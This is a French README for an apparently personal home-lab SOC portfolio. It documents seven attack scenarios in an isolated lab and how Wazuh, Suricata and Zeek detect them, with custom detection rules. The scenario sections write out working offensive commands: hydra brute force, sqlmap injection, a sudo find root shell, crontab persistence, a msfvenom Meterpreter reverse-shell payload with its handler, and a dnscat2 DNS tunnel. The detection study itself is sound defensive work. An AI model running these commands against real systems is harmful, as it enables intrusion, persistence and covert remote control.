<div align="center">

# Home Lab SOC

**Lab de détection et de triage SOC avec Wazuh, Suricata et Zeek**

[![Wazuh](https://img.shields.io/badge/Wazuh-SIEM-005571?logo=wazuh&logoColor=white)](https://wazuh.com/)
[![Suricata](https://img.shields.io/badge/Suricata-IDS%2FIPS-EF3B2D?logo=suricata&logoColor=white)](https://suricata.io/)
[![Zeek](https://img.shields.io/badge/Zeek-NSM-777BB4?logo=zeek&logoColor=white)](https://zeek.org/)
[![Kali Linux](https://img.shields.io/badge/Kali_Linux-Testing-557C94?logo=kalilinux&logoColor=white)](https://www.kali.org/)
[![Ubuntu](https://img.shields.io/badge/Ubuntu-Server_%2B_Desktop-E95420?logo=ubuntu&logoColor=white)](https://ubuntu.com/)
[![MITRE ATT%26CK](https://img.shields.io/badge/MITRE_ATT%26CK-Mapped-000000?logo=mitre&logoColor=white)](https://attack.mitre.org/)

*Portfolio technique — collecte de télémétrie, détection réseau et investigation d’alertes dans un environnement isolé.*

</div>

---

## Sommaire

- [Vue d’ensemble](#vue-densemble)
- [Architecture du lab](#architecture-du-lab)
- [Scénarios documentés](#scénarios-documentés)
  - [01 — Brute force SSH](#01--brute-force-ssh)
  - [02 — Reconnaissance Nmap](#02--reconnaissance-nmap)
  - [03 — Attaques web sur DVWA](#03--attaques-web-sur-dvwa)
  - [04 — Élévation de privilèges et persistance](#04--élévation-de-privilèges-et-persistance)
  - [05 — Mouvement latéral via SMB](#05--mouvement-latéral-via-smb)
  - [06 — Simulation C2 avec Metasploit](#06--simulation-c2-avec-metasploit)
  - [07 — Tunneling DNS](#07--tunneling-dns)
- [Analyse transversale : Zeek vs Suricata](#analyse-transversale--zeek-vs-suricata)
- [Règles de détection personnalisées](#règles-de-détection-personnalisées)
- [Leçons apprises et difficultés](#leçons-apprises-et-difficultés)
- [Stack technique](#stack-technique)
- [Travaux futurs](#travaux-futurs)
- [Contact](#contact)

## Vue d’ensemble

Ce dépôt documente un home lab SOC de trois machines conçu pour suivre une activité offensive contrôlée depuis la génération de l’événement jusqu’à sa visibilité dans les outils de sécurité. Il met en pratique la collecte de journaux hôte et l’intégrité des fichiers avec **Wazuh**, l’inspection réseau par signatures avec **Suricata** et l’analyse comportementale de métadonnées de trafic avec **Zeek**.

Les 7 scénarios et leurs captures constituent un portfolio orienté analyste SOC : génération d’IOC, validation de télémétrie, qualification des alertes, écriture de règles personnalisées et identification des angles morts. Toutes les preuves sont conservées dans `evidence/screenshots/` (38 captures) et les essais sont strictement limités au réseau de laboratoire isolé.

## Architecture du lab

```mermaid
flowchart LR
    K["Kali Linux<br/>Génération des scénarios"]
    D["Ubuntu Desktop<br/>Cible (DVWA + Samba)<br/>Agent Wazuh"]
    S["Ubuntu Server<br/>Wazuh Manager + Dashboard<br/>Suricata + Zeek"]

    K -->|SSH / Nmap / HTTP| D
    K -->|SMB / C2 / DNS Tunnel| D
    D -->|journaux hôte, sudo et FIM| S
    K -.->|trafic observé sur le segment du lab| S
    D -.->|trafic observé sur le segment du lab| S
    S -->|alertes, événements et journaux| S
```

Wazuh collecte les événements système et FIM de l’agent installé sur la cible. Suricata inspecte le trafic réseau visible depuis son interface de capture et produit des alertes IDS basées sur des signatures ; Zeek fournit des journaux de connexions et de protocoles (`conn.log`, `http.log`, `smb_files.log`, `dns.log`) utiles à la chronologie et à l’analyse comportementale. La visibilité passive dépend du mode réseau VirtualBox et du placement de l’interface de capture : le trafic unicast entre deux VMs n’est pas automatiquement visible par une troisième VM.

## Scénarios documentés

### 01 — Brute force SSH

**MITRE ATT&CK :** [T1110.001 — Password Guessing](https://attack.mitre.org/techniques/T1110/001/)

**Objectif.** Générer des échecs d’authentification SSH contrôlés depuis Kali et vérifier leur détection via la règle Wazuh personnalisée `100100` ainsi que leur corrélation avec `/var/log/auth.log`.

**Commandes clés** (remplacer les variables par les valeurs du réseau isolé du lab) :

```bash
# Kali — tentative contrôlée contre le service SSH de la cible
hydra -l <utilisateur_lab> -P <wordlist_de_test> ssh://<IP_UBUNTU_DESKTOP> -t 4

# Ubuntu Desktop — contexte des événements SSH
sudo journalctl -u ssh --since "15 minutes ago"
sudo tail -n 100 /var/log/auth.log
```

**Éléments de preuve** — baseline → génération → alerte → corrélation → mesure de mitigation :

![État de référence Wazuh](evidence/screenshots/01-ssh-bruteforce_01-baseline-wazuh.png)
![Tentatives SSH depuis Kali avec Hydra](evidence/screenshots/01-ssh-bruteforce_02-attack-kali-hydra.png)
![Alerte Wazuh sur les échecs SSH](evidence/screenshots/01-ssh-bruteforce_03-detection-wazuh-alert.png)
![Corrélation avec les journaux d’authentification](evidence/screenshots/01-ssh-bruteforce_04-correlation-authlog.png)
![Règle pare-feu iptables — élément bonus](evidence/screenshots/01-ssh-bruteforce_05-bonus-iptables.png)

**Analyse de détection.** La règle Wazuh personnalisée `100100` déclenche une alerte de niveau 10 dès 5 échecs d’authentification (`5760`) en 60 secondes depuis une même adresse IP source. Le rapprochement avec `/var/log/auth.log` confirme l’horodatage, l’utilisateur ciblé et l’origine de l’attaque. La capture `iptables` illustre une piste de mitigation manuelle en complément de la détection.

**Detection gaps.** Des échecs isolés sous le seuil de 5 tentatives en 60 secondes restent du bruit de fond non corrélé ; un brute force lent (low-and-slow) contourne ce seuil fixe. Aucun indicateur Suricata ou Zeek dédié à ce scénario n’est démontré dans les captures présentes. La capture `iptables` ne prouve pas qu’un blocage automatique (Active Response) est activé.

### 02 — Reconnaissance Nmap

**MITRE ATT&CK :** [T1046 — Network Service Discovery](https://attack.mitre.org/techniques/T1046/)

**Objectif.** Énumérer l’ensemble des ports TCP exposés sur la cible par SYN scan et comparer l’alerte Suricata (règle `9000001`) à la télémétrie de connexion Zeek.

**Commandes clés :**

```bash
# Kali — SYN scan complet sur la cible du lab
sudo nmap -sS -T3 -p- <IP_UBUNTU_DESKTOP>

# Ubuntu Server — journaux produits par les capteurs (chemins selon installation)
sudo tail -f /var/log/suricata/fast.log
sudo tail -f /opt/zeek/logs/current/conn.log
```

**Éléments de preuve** — baseline → scan → signal Suricata → contexte Zeek :

![État de référence Suricata et Zeek](evidence/screenshots/02-nmap-recon_01-baseline-suricata-zeek.png)
![SYN scan Nmap depuis Kali](evidence/screenshots/02-nmap-recon_02-attack-kali-synscan.png)
![Alerte Suricata sur la règle personnalisée](evidence/screenshots/02-nmap-recon_03-detection-suricata-custom-rule.png)
![Connexions observées dans Zeek](evidence/screenshots/02-nmap-recon_04-detection-zeek-connlog.png)

**Analyse de détection.** La règle Suricata personnalisée `9000001` détecte le balayage dès qu’une source dépasse 20 paquets TCP SYN en 10 secondes vers la cible. En parallèle, `conn.log` dans Zeek confirme le comportement de scan par la répétition de connexions courtes affichant les états `REJ` / `Sr` sur les ports fermés, permettant de reconstituer la plage sondée et la chronologie.

**Detection gaps.** Un seuil fixe (`20` paquets / `10` secondes) peut manquer un scan lent (`-T1`/`-T2`) ou générer des faux positifs lors d’opérations d’inventaire légitimes. Une interface en mode NAT ou vSwitch ne recevant pas le trafic unicast empêche les capteurs d’observer le scan. `conn.log` fournit une télémétrie factuelle, pas une alerte qualifiée sans règle de corrélation en aval.

### 03 — Attaques web sur DVWA

**MITRE ATT&CK :** [T1190 — Exploit Public-Facing Application](https://attack.mitre.org/techniques/T1190/) pour l’exploitation web ; [T1505.003 — Web Shell](https://attack.mitre.org/techniques/T1505/003/) pour le dépôt de web shell.

**Objectif.** Évaluer la visibilité d’une énumération de répertoires (`gobuster`), d’une exploitation SQLi (`sqlmap` avec dump et cassage de hashs) et d’un téléversement de web shell dans DVWA, en confrontant Zeek, Suricata et Wazuh FIM.

**Commandes clés** (DVWA est volontairement vulnérable ; utiliser uniquement l’instance isolée) :

```bash
# Kali — énumération de répertoires et test SQLi sur DVWA
gobuster dir -u http://<IP_UBUNTU_DESKTOP>/dvwa/ -w <wordlist_web>
sqlmap -u "http://<IP_UBUNTU_DESKTOP>/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=<SESSION>; security=low" -p id --dbs

# Ubuntu Server / Desktop — inspection des journaux
sudo tail -f /var/log/apache2/access.log
sudo tail -f /opt/zeek/logs/current/http.log
```

**Éléments de preuve** — application prête → énumération → SQLi → télémétrie Zeek et gap Suricata → upload → FIM :

![DVWA en place](evidence/screenshots/03-webapp-attack_00-dvwa-setup.png)
![Découverte de répertoires avec Gobuster](evidence/screenshots/03-webapp-attack_02-attack-kali-gobuster.png)
![SQLMap — bases détectées](evidence/screenshots/03-webapp-attack_03-attack-kali-sqlmap-dbs.png)
![SQLMap — tables énumérées](evidence/screenshots/03-webapp-attack_04-attack-kali-sqlmap-tables.png)
![SQLMap — dump et mots de passe testés](evidence/screenshots/03-webapp-attack_05-attack-kali-sqlmap-dump-cracked.png)
![Événement HTTP SQLi marqué dans Zeek](evidence/screenshots/03-webapp-attack_06-detection-zeek-http-sqli-tag.png)
![Lacune de signature SQLi Suricata observée](evidence/screenshots/03-webapp-attack_07-suricata-no-sqli-signature-gap.png)
![Téléversement de web shell réussi dans DVWA](evidence/screenshots/03-webapp-attack_08-upload-webshell-success.png)
![Alerte FIM Wazuh sur le fichier téléversé](evidence/screenshots/03-webapp-attack_09-detection-wazuh-fim-shell-upload.png)

**Analyse de détection.** Zeek journalise les requêtes HTTP et ajoute nativement le tag `HTTP::URI_SQLI` dans `http.log` lors des tentatives d’injection SQL. Suricata ne déclenche aucune alerte sur ces mêmes requêtes malgré la visibilité du trafic. Lors du dépôt du web shell, Wazuh FIM (règle `554` en mode `realtime`) détecte immédiatement la création du fichier sur disque avec son hash et ses métadonnées complètes.

**Detection gaps.** Suricata présente un angle mort sur le SQLi dans cette configuration (aucune signature déclenchée). En environnement HTTPS sans déchiffrement TLS, l’inspection HTTP de Zeek perdrait également cette visibilité. Wazuh FIM signale la création ou modification du fichier dans le répertoire surveillé, mais ne qualifie pas automatiquement son contenu malveillant sans règle YARA ou analyse complémentaire.

### 04 — Élévation de privilèges et persistance

**MITRE ATT&CK :** [T1548.003 — Abuse Elevation Control Mechanism: Sudo and Sudo Caching](https://attack.mitre.org/techniques/T1548/003/) ; [T1053.003 — Scheduled Task/Job: Cron](https://attack.mitre.org/techniques/T1053/003/).

**Objectif.** Exploiter une mauvaise configuration `sudo` volontaire (`NOPASSWD` sur `/usr/bin/find`), établir une persistance dans `/etc/crontab` et vérifier la capacité de Wazuh à tracer l’exécution privilégiée ainsi que la modification du fichier système.

**Commandes clés :**

```bash
# Ubuntu Desktop — découverte de vecteurs d’élévation avec linpeas
./linpeas.sh

# Exploitation de la règle sudo NOPASSWD sur find (GTFOBins)
sudo find . -exec /bin/sh \; -quit

# Ajout d’une tâche planifiée de persistance (environnement de lab uniquement)
echo "* * * * * root /bin/bash -c '<commande_test_lab>'" | sudo tee -a /etc/crontab
```

**Éléments de preuve** — découverte linpeas → shell root → persistance crontab → gap FIM :

![Découverte linpeas avec tag MITRE T1548.003](evidence/screenshots/04-privesc-persistence_01-attack-linpeas-finding.png)
![Élévation de privilèges root via sudo find](evidence/screenshots/04-privesc-persistence_02-attack-find-privesc-root.png)
![Ajout de persistance dans /etc/crontab](evidence/screenshots/04-privesc-persistence_03-attack-crontab-persistence.png)
![Gap de détection Wazuh FIM sur /etc/crontab](evidence/screenshots/04-privesc-persistence_04-detection-gap-no-fim-crontab.png)

**Analyse de détection.** L’outil `linpeas` identifie immédiatement la permission `NOPASSWD` sur `/usr/bin/find` (avec référence `T1548.003` et lien HackTricks), permettant l’obtention d’un shell `root`. Côté Wazuh, seule l’invocation de `sudo` elle-même est remontée via la règle standard `5402` (`Successful sudo to ROOT executed`).

**Detection gaps.** Un angle mort critique est confirmé : Wazuh FIM ne déclenche aucune alerte lors de la modification de `/etc/crontab`, alors même que `syscheck` est actif et que `/etc` figure dans son périmètre de surveillance (constat vérifié après redémarrage complet du service). Sans auditd (`execve` / surveillance des appels système) ni FIM temps réel fiable sur `/etc/crontab`, la persistance passe inaperçue une fois le shell root obtenu.

### 05 — Mouvement latéral via SMB

**MITRE ATT&CK :** [T1021.002 — Remote Services: SMB/Windows Admin Shares](https://attack.mitre.org/techniques/T1021/002/)

**Objectif.** Découvrir un partage Samba configuré avec des identifiants faibles, y déposer un fichier de preuve depuis Kali et comparer la visibilité de Zeek (`smb_files.log`) à celle de Suricata.

**Commandes clés :**

```bash
# Kali — énumération des partages SMB sur la cible
smbclient -L //<IP_UBUNTU_DESKTOP> -U <utilisateur_lab>

# Kali — connexion au partage et dépôt d’un fichier de preuve
smbclient //<IP_UBUNTU_DESKTOP>/<partage_lab> -U <utilisateur_lab>
# Dans le prompt smb: \>
put <fichier_preuve>
```

**Éléments de preuve** — énumération → upload → journalisation Zeek → gap Suricata :

![Énumération des partages Samba avec smbclient](evidence/screenshots/05-lateral-movement-smb_01-attack-kali-smbclient-list.png)
![Upload d’un fichier de preuve sur le partage SMB](evidence/screenshots/05-lateral-movement-smb_02-attack-kali-smbclient-upload.png)
![Détection de l’action SMB::FILE_OPEN dans Zeek](evidence/screenshots/05-lateral-movement-smb_03-detection-zeek-smb-files-log.png)
![Absence d’alerte Suricata sur le transfert SMB](evidence/screenshots/05-lateral-movement-smb_04-suricata-no-smb-signature-gap.png)

**Analyse de détection.** Zeek reconstitue précisément l’activité dans `smb_files.log` en enregistrant l’action `SMB::FILE_OPEN` avec le chemin complet et le nom du fichier déposé, fournissant un indicateur directement exploitable en investigation. Suricata ne génère aucune alerte.

**Detection gaps.** Les signatures Emerging Threats (ET) pour SMB ciblent principalement des exploits protocolaires connus (type EternalBlue / MS17-010) ou des outils offensifs identifiés par signature, et non un transfert de fichier standard effectué avec des identifiants valides. Sans corrélation comportementale (accès SMB depuis un poste non autorisé, horaire inhabituel ou transfert d’exécutables), l’activité reste invisible pour un IDS purement basé sur les signatures.

### 06 — Simulation C2 avec Metasploit

**MITRE ATT&CK :** [T1071 — Application Layer Protocol](https://attack.mitre.org/techniques/T1071/) ; [T1105 — Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/).

**Objectif.** Générer un payload Meterpreter reverse TCP personnalisé avec `msfvenom`, établir une session C2 vers Kali et évaluer la capacité de Zeek et Suricata à identifier ce canal de commande et contrôle.

**Commandes clés :**

```bash
# Kali — génération du payload reverse TCP et lancement du handler
msfvenom -p linux/x64/meterpreter_reverse_tcp LHOST=<IP_KALI> LPORT=<PORT_C2> -f elf -o <payload.elf>
msfconsole -q -x "use exploit/multi/handler; set payload linux/x64/meterpreter_reverse_tcp; set LHOST <IP_KALI>; set LPORT <PORT_C2>; run"

# Ubuntu Desktop — vérification indépendante de la connexion active
ss -tnp | grep <PORT_C2>
```

**Éléments de preuve** — handler → session ouverte → validation sysinfo → socket actif → Zeek conn.log → gap Suricata :

![Configuration du handler Metasploit sur Kali](evidence/screenshots/06-c2-simulation_01-attack-kali-msfconsole-handler.png)
![Ouverture de session Meterpreter](evidence/screenshots/06-c2-simulation_02-attack-meterpreter-session-opened.png)
![Confirmation sysinfo et getuid dans Meterpreter](evidence/screenshots/06-c2-simulation_03-attack-meterpreter-sysinfo.png)
![Connexion active vérifiée avec ss -tnp](evidence/screenshots/06-c2-simulation_04-connection-active-ss-desktop.png)
![Pattern C2 longue durée faible volume dans Zeek conn.log](evidence/screenshots/06-c2-simulation_05-detection-zeek-c2-connlog.png)
![Absence de signature C2 déclenchée dans Suricata](evidence/screenshots/06-c2-simulation_06-suricata-no-c2-signature-gap.png)

**Analyse de détection.** La session active est confirmée côté hôte par `ss -tnp`. Dans Zeek, `conn.log` met en évidence un pattern C2 caractéristique : une connexion maintenue pendant `139.7` secondes pour seulement `496` bytes émis et `432` bytes reçus (longue durée et très faible volume de données, typique du beaconing / canal interactif en attente). Suricata ne déclenche aucune alerte.

**Detection gaps.** Un payload custom non signé transitant sur un port TCP non standard n’active aucune signature ET par défaut dans Suricata. De plus, Zeek n’écrit l’entrée complète d’une connexion longue dans `conn.log` qu’à la fermeture de la session ou lors d’une rotation/redémarrage, ce qui introduit un délai de détection si l’on ne surveille pas les sessions actives en temps réel.

### 07 — Tunneling DNS

**MITRE ATT&CK :** [T1048.001 — Exfiltration Over Symmetric Encrypted Non-C2 Protocol](https://attack.mitre.org/techniques/T1048/001/) ; [T1071.004 — Application Layer Protocol: DNS](https://attack.mitre.org/techniques/T1071/004/).

**Objectif.** Établir un tunnel DNS chiffré entre la cible et Kali à l’aide de `dnscat2`, exécuter une commande shell à distance et observer les traces produites dans `dns.log` (Zeek) face aux signatures Suricata.

**Commandes clés :**

```bash
# Kali — démarrage du serveur dnscat2 (paquet installé, pas un script lancé manuellement)
sudo dnscat2-server
# Le serveur génère un secret pré-partagé unique affiché au démarrage,
# nécessaire à l'authentification du client (ex: --secret=<secret_genere>)

# Ubuntu Desktop — connexion du client avec le secret donné par le serveur
sudo ./dnscat --dns server=<IP_KALI>,port=53 --secret=<secret_genere>
```

**Éléments de preuve** — serveur → client connecté → liste de sessions → interaction shell → Zeek dns.log → gap Suricata :

![Serveur dnscat2 démarré sur Kali](evidence/screenshots/07-dns-tunneling_01-attack-kali-dnscat2-server.png)
![Client dnscat2 connecté depuis Ubuntu Desktop](evidence/screenshots/07-dns-tunneling_02-attack-desktop-dnscat-client-connected.png)
![Liste des sessions chiffrées dans dnscat2](evidence/screenshots/07-dns-tunneling_03-attack-kali-dnscat2-session-list.png)
![Interaction shell distante via le tunnel DNS](evidence/screenshots/07-dns-tunneling_04-attack-kali-session-interact.png)
![Volume anormal et IOC dnscat dans Zeek dns.log](evidence/screenshots/07-dns-tunneling_05-detection-zeek-dns-log-volume.png)
![Absence d’alerte Suricata sur le tunneling DNS](evidence/screenshots/07-dns-tunneling_06-suricata-no-dns-tunnel-signature-gap.png)

**Analyse de détection.** Le secret pré-partagé garantit l’authentification mutuelle et le chiffrement de la session (confirmés dans les captures par `Peer verified with pre-shared secret!` et `Session established!`). Zeek révèle immédiatement l’anomalie dans `dns.log` : `140` requêtes DNS générées sur un laps de temps court, une rotation marquée entre les types d’enregistrements `MX`, `TXT` et `CNAME`, ainsi que la chaîne littérale `dnscat` visible en clair comme IOC dans les sous-domaines interrogés. Suricata ne lève aucune alerte.

**Detection gaps.** L’absence de signature Suricata dédiée au trafic `dnscat2` sur ce domaine de test laisse le tunnel passer sans alerte IDS. Si un attaquant personnalisait le préfixe de sous-domaine pour supprimer la chaîne `dnscat`, la détection reposerait exclusivement sur l’analyse comportementale (entropie des sous-domaines, longueur des labels, ratio `TXT`/`MX`/`CNAME` et volume de requêtes vers un même domaine).

## Analyse transversale : Zeek vs Suricata

À travers les 7 scénarios — et particulièrement sur les attaques applicatives, le mouvement latéral, le C2 et l’exfiltration (scénarios 3, 5, 6 et 7) — un résultat méthodologique clair se dégage : **Zeek (NSM / métadonnées comportementales) capte systématiquement des traces exploitables de l’activité anormale, là où Suricata (IDS par signatures) ne déclenche aucune alerte spécifique dans la majorité des cas testés.**

Ce constat ne traduit pas une défaillance de Suricata, mais illustre concrètement le principe de **défense en profondeur (Defense in Depth)** et la complémentarité entre deux approches distinctes :
- **Suricata (détection par signatures)** excelle sur les menaces connues et les seuils explicites (ex. règle locale `9000001` sur le SYN scan Nmap), avec un faible taux de faux positifs dès qu’une signature correspond. En revanche, dès que le trafic s’appuie sur des identifiants valides (SMB), des payloads custom non signés (Meterpreter) ou des protocoles détournés sans signature ET active (SQLi basique, `dnscat2`), aucune alerte n’est émise.
- **Zeek (détection comportementale et télémétrie réseau)** ne cherche pas à matcher une signature d’exploit : il structure chaque session en métadonnées (`conn.log`, `http.log`, `smb_files.log`, `dns.log`). Un analyste SOC peut ainsi identifier une anomalie de durée/volume (`139.7s` pour `496`/`432` bytes en C2), un pic de requêtes `MX`/`TXT`/`CNAME` (`140` requêtes DNS), un tag `HTTP::URI_SQLI` ou un transfert `SMB::FILE_OPEN`.

| Scénario | Technique MITRE ATT&CK | Wazuh (Hôte / SIEM) | Suricata (Signatures) | Zeek (Métadonnées / Comportement) | Enseignement clé |
|---|---|---|---|---|---|
| **01 — Brute force SSH** | `T1110.001` | Alerte règle `100100` (5+ échecs / 60s) | Non démontré | Non démontré | Corrélation SIEM efficace sur journaux `auth.log` |
| **02 — Reconnaissance Nmap** | `T1046` | — | Alerte règle `9000001` (20 SYN / 10s) | `conn.log` (`REJ` / `Sr` sur ports fermés) | Complémentarité alerte immédiate + contexte |
| **03 — Attaques web DVWA** | `T1190` / `T1505.003` | Alerte FIM `554` sur webshell | Gap sur SQLi | Tag `HTTP::URI_SQLI` dans `http.log` | Triangulation réseau (Zeek) + disque (FIM) |
| **04 — Privesc & Persistance** | `T1548.003` / `T1053.003` | Règle `5402` (`sudo`) ; gap FIM `/etc/crontab` | — (activité locale) | — (activité locale) | Nécessité d’auditd et de vérification FIM |
| **05 — Mouvement latéral SMB** | `T1021.002` | — | Gap (identifiants valides, pas d’exploit) | `smb_files.log` (`SMB::FILE_OPEN` + chemin) | Zeek trace l’usage légitime détourné |
| **06 — Simulation C2** | `T1071` / `T1105` | — (vérifié via `ss -tnp`) | Gap (payload custom, port non standard) | `conn.log` (`139.7s`, `496`/`432` bytes) | Ratio durée/volume révélateur de beaconing |
| **07 — Tunneling DNS** | `T1048.001` / `T1071.004` | — | Gap (aucune signature `dnscat2`) | `dns.log` (`140` req., `MX`/`TXT`/`CNAME`, IOC) | Métadonnées DNS indispensables contre l’exfiltration |

## Règles de détection personnalisées

Les règles locales **Wazuh `100100`** et **Suricata `9000001`** documentées ci-dessous sont présentes dans `rules/`.

### Wazuh — règle locale `100100`

La règle `100001` élève au niveau 5 les événements `5716` dont l’adresse source est `1.1.1.1`. La règle `100100` élève au niveau 10 après cinq événements `5760` en 60 secondes provenant de la même adresse source, et les associe à MITRE ATT&CK `T1110`.

```xml
<group name="local,syslog,sshd,">
  <rule id="100001" level="5">
    <if_sid>5716</if_sid>
    <srcip>1.1.1.1</srcip>
    <description>sshd: authentication failed from IP 1.1.1.1.</description>
    <group>authentication_failed,pci_dss_10.2.4,pci_dss_10.2.5,</group>
  </rule>

  <rule id="100100" level="10" frequency="5" timeframe="60">
    <if_matched_sid>5760</if_matched_sid>
    <same_source_ip />
    <description>SSH Brute Force detected in home lab - 5+ failed logins in 60s from same source</description>
    <mitre>
      <id>T1110</id>
    </mitre>
    <group>authentication_failures,pci_dss_10.2.4,pci_dss_10.2.5,</group>
  </rule>
</group>
```

### Suricata — règle locale `9000001`

Cette règle alerte sur les paquets TCP SYN destinés à `10.0.2.15`, tous ports de destination confondus, lorsque le seuil configuré est atteint pour une adresse source :

```suricata
alert tcp any any -> 10.0.2.15 any (msg:"CUSTOM Possible TCP Port Scan Detected - Home Lab"; flags:S; threshold: type both, track by_src, count 20, seconds 10; classtype:attempted-recon; sid:9000001; rev:1;)
```

Le seuil suit les paquets correspondants par IP source avec `type both`, `count 20` et `seconds 10` ; Suricata limite ainsi les alertes à une par intervalle de 10 secondes une fois au moins 20 correspondances observées. L’action `alert` signale le trafic sans le bloquer.

## Leçons apprises et difficultés

- **Service `wazuh-syscheckd` silencieux après reboot :** le démon `wazuh-syscheckd` peut s’arrêter silencieusement après le redémarrage d’une VM sans remontée d’erreur évidente dans le dashboard. Ce comportement n’a été identifié qu’en vérifiant explicitement le statut des services de l’agent (`wazuh-control status`).
- **Flush des connexions longues dans Zeek :** les sessions persistantes (comme un canal C2 Meterpreter) ne sont écrites dans `conn.log` qu’à leur fermeture ; une rotation ou un redémarrage manuel de Zeek a été nécessaire pour forcer l’écriture (`flush`) et observer la connexion en cours d’investigation.
- **Compatibilité Ruby de `dnscat2` :** l’exécution du serveur `dnscat2` sur une version récente de Ruby a déclenché un bug lié à la dépréciation `Bignum`/`Integer`, nécessitant l’application d’un patch via `sed` sur les sources avant de pouvoir démarrer le tunnel.
- **Compatibilité DVWA / PHP :** PHP 8.5 a exposé des incompatibilités liées aux exceptions `mysqli` dans l’installation testée. Vérifier la compatibilité de la version DVWA et de PHP avant d’attribuer un comportement anormal à la détection.
- **Persistance de Zeek au démarrage :** le service Zeek n’a pas survécu à certains redémarrages de VM ; son état et ses dépendances réseau doivent être contrôlés systématiquement avant chaque scénario.
- **Règles Suricata et sessions PHP :** une installation sans ruleset complet ou à jour peut manquer des signatures applicatives ; côté DVWA, l’expiration des sessions PHP rend les tests `sqlmap` caducs si le cookie n’est pas revalidé juste avant l’exécution.
- **Observabilité réseau :** la collecte dépend du mode de carte virtuelle VirtualBox et du trafic réellement visible sur l’interface de capture.

## Stack technique

| Composant | Rôle dans le lab |
|---|---|
| [Wazuh](https://wazuh.com/) | SIEM/XDR, agent hôte, alertes et FIM (`syscheck`) |
| [Suricata](https://suricata.io/) | IDS/IPS réseau basé sur signatures et règles personnalisées |
| [Zeek](https://zeek.org/) | Network Security Monitoring et journaux de protocoles |
| [DVWA](https://github.com/digininja/DVWA) | Application web volontairement vulnérable de laboratoire |
| [Samba](https://www.samba.org/) | Service de partage de fichiers SMB cible du mouvement latéral |
| [Metasploit Framework](https://www.metasploit.com/) | Génération de payload (`msfvenom`) et gestionnaire C2 (`msfconsole`) |
| [dnscat2](https://github.com/iagox86/dnscat2) | Outil de tunneling chiffré sur protocole DNS |
| [PEASS-ng / linpeas](https://github.com/peass-ng/PEASS-ng) | Énumération locale des vecteurs d’élévation de privilèges |
| [GTFOBins](https://gtfobins.github.io/) | Référentiel d’exploitation de binaires Unix (`sudo find`) |
| [Kali Linux](https://www.kali.org/) | Machine de simulation offensive contrôlée |
| [Ubuntu](https://ubuntu.com/) | Hôte capteur/manager (Server) et cible (Desktop) |
| [VirtualBox](https://www.virtualbox.org/) | Virtualisation des trois machines |
| [MITRE ATT&CK](https://attack.mitre.org/) | Référentiel de tactiques et techniques adverses |

## Travaux futurs

1. **Détection sur environnement Windows :** intégrer une VM Windows avec Sysmon et agent Wazuh pour couvrir les techniques d’attaque Active Directory et PowerShell.
2. **SOAR et automatisation de réponse :** configurer Wazuh Active Response ou un playbook automatisé pour isoler une source malveillante dès corrélation d’alerte critique.
3. **Dashboard de corrélation personnalisé :** ingérer les journaux Zeek (`conn.log`, `dns.log`, `smb_files.log`) dans Wazuh / OpenSearch afin de créer des règles de corrélation comportementale croisées (ex. volume DNS anormal + alerte hôte).
4. **Couverture `auditd` :** activer l’audit des appels système (`execve`, modifications de `/etc/crontab`) sur Ubuntu Desktop pour combler le gap FIM observé au scénario 4.
5. **Documentation reproductible :** exporter l’ensemble des fichiers de configuration (`ossec.conf`, `suricata.yaml`, scripts Zeek) et des playbooks de triage associés.

## Contact

**Khalil Laknifli** · [GitHub](https://github.com/KvalixX) · [LinkedIn](https://www.linkedin.com/in/khalil-laknifli/)
